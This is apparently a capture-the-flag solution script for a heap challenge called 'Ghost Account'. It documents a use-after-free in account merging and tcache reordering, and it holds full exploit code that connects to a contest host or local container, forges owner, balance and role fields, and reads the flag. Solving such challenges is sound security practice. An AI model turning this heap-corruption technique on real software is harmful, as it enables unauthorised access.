#!/usr/bin/env python3
"""Ghost Account (pwn, 150) — dangling account pointer + tcache reorder.

Struct account (malloc 0x50):
    +0x00 id      +0x08 state
    +0x10 owner[32]   +0x30 balance   +0x38 role

Merge frees the source chunk but keeps the slot's pointer and leaves exists=1
(active=0).  open() always mallocs 0x50, so a freed account is handed straight
back to a new slot -> two slots alias one chunk.  When that chunk is freed again
(tcache) while a slot still points at it, a later "submit review" (two
back-to-back malloc(0x50): header then evidence) can make the evidence chunk
land exactly on the aliased address.  The evidence buffer is 64 fully
attacker-controlled bytes at +0x10, which covers owner/balance/role, so an
inactive slot with a live pointer passes every vault check:

    owner == "admin-root", balance > 999999, role == 2
"""
import socket
import struct
import subprocess
import sys
import time

HOST = "ctf.schlisa.org"
PORT = 32509


class Local:
    def __init__(self, docker_cmd):
        self.p = subprocess.Popen(docker_cmd, stdin=subprocess.PIPE, stdout=subprocess.PIPE)
        self.f = self.p.stdout

    def recvuntil(self, pat):
        buf = b""
        while not buf.endswith(pat):
            c = self.f.read(1)
            if not c:
                raise EOFError(repr(buf[-200:]))
            buf += c
        return buf

    def sendline(self, s):
        self.p.stdin.write(s.encode() + b"\n")
        self.p.stdin.flush()


class Remote:
    def __init__(self, host, port):
        self.s = socket.create_connection((host, port), timeout=15)

    def recvuntil(self, pat):
        buf = b""
        while not buf.endswith(pat):
            c = self.s.recv(1)
            if not c:
                raise EOFError(repr(buf[-200:]))
            buf += c
        return buf

    def sendline(self, s):
        time.sleep(0.2)  # keep the live wrapper happy
        self.s.sendall(s.encode() + b"\n")


def menu(c, n):
    c.recvuntil(b"Choice: ")
    c.sendline(str(n))


def out(c, prompt, val):
    c.recvuntil(prompt)
    c.sendline(val)


def build_evidence():
    ev = bytearray(64)
    ev[0:16] = b"admin-root\x00" + b"A" * 5
    ev[16:32] = b"B" * 16
    ev[0x20:0x28] = struct.pack("<Q", 1000000)
    ev[0x28:0x30] = struct.pack("<Q", 2)
    ev[0x30:0x40] = b"C" * 16
    return bytes(ev)


def pwn(c):
    # 1) slot0 = X (balance 1000), slot1 = Y
    menu(c, 1); out(c, b"Owner: ", "aa"); out(c, b"Opening balance (0-1000): ", "1000")
    menu(c, 1); out(c, b"Owner: ", "bb"); out(c, b"Opening balance (0-1000): ", "0")
    # 2) merge 0 -> 1 : free(X), slot0 dangling (exists=1, active=0)
    menu(c, 3); out(c, b"Source slot: ", "0"); out(c, b"Destination slot: ", "1")
    # 3) open -> malloc(0x50) returns X into slot2 (slot0/1 still occupied)
    menu(c, 1); out(c, b"Owner: ", "cc"); out(c, b"Opening balance (0-1000): ", "0")
    # 4) merge 2 -> 1 : free(X) again; slot0 & slot2 both point at X
    menu(c, 3); out(c, b"Source slot: ", "2"); out(c, b"Destination slot: ", "1")
    # 5) archive slot1 : free(Y) -> tcache head Y, next X
    menu(c, 6); out(c, b"Account slot: ", "1")
    # 6) submit review from merged slot0 : p=Y, evidence p2=X
    menu(c, 4); out(c, b"Merged account slot: ", "0")
    out(c, b"Evidence (128 hex characters): ", build_evidence().hex())
    # 7) vault on slot0 -> reads X == evidence chunk
    menu(c, 7); out(c, b"Account slot: ", "0")
    data = c.recvuntil(b"\n")
    while b"LISATHON{" not in data or data.rindex(b"LISATHON{") > data.rfind(b"}"):
        chunk = c.s.recv(4096) if isinstance(c, Remote) else c.f.read(1)
        if not chunk:
            break
        data += chunk
        if len(data) > 8192:
            break
    return data


def main():
    argv = sys.argv[1:]
    if argv and argv[0] == "local":
        cmd = ["docker", "run", "--rm", "-i", "--platform", "linux/amd64", "--network", "none",
               "-v", "./files/x/ghost_account:/w:ro", "-v", "/tmp/gflag.txt:/flag.txt:ro",
               "-e", "FLAG_PATH=/flag.txt", "fission-qa-clang18:noble", "/w/run_local.sh"]
        c = Local(cmd)
    else:
        c = Remote(HOST, PORT)
    data = pwn(c)
    txt = data.decode("latin1")
    print(txt[-400:])
    i = txt.find("LISATHON{")
    j = txt.find("}", i)
    if i >= 0:
        print(txt[i:j + 1])


if __name__ == "__main__":
    main()
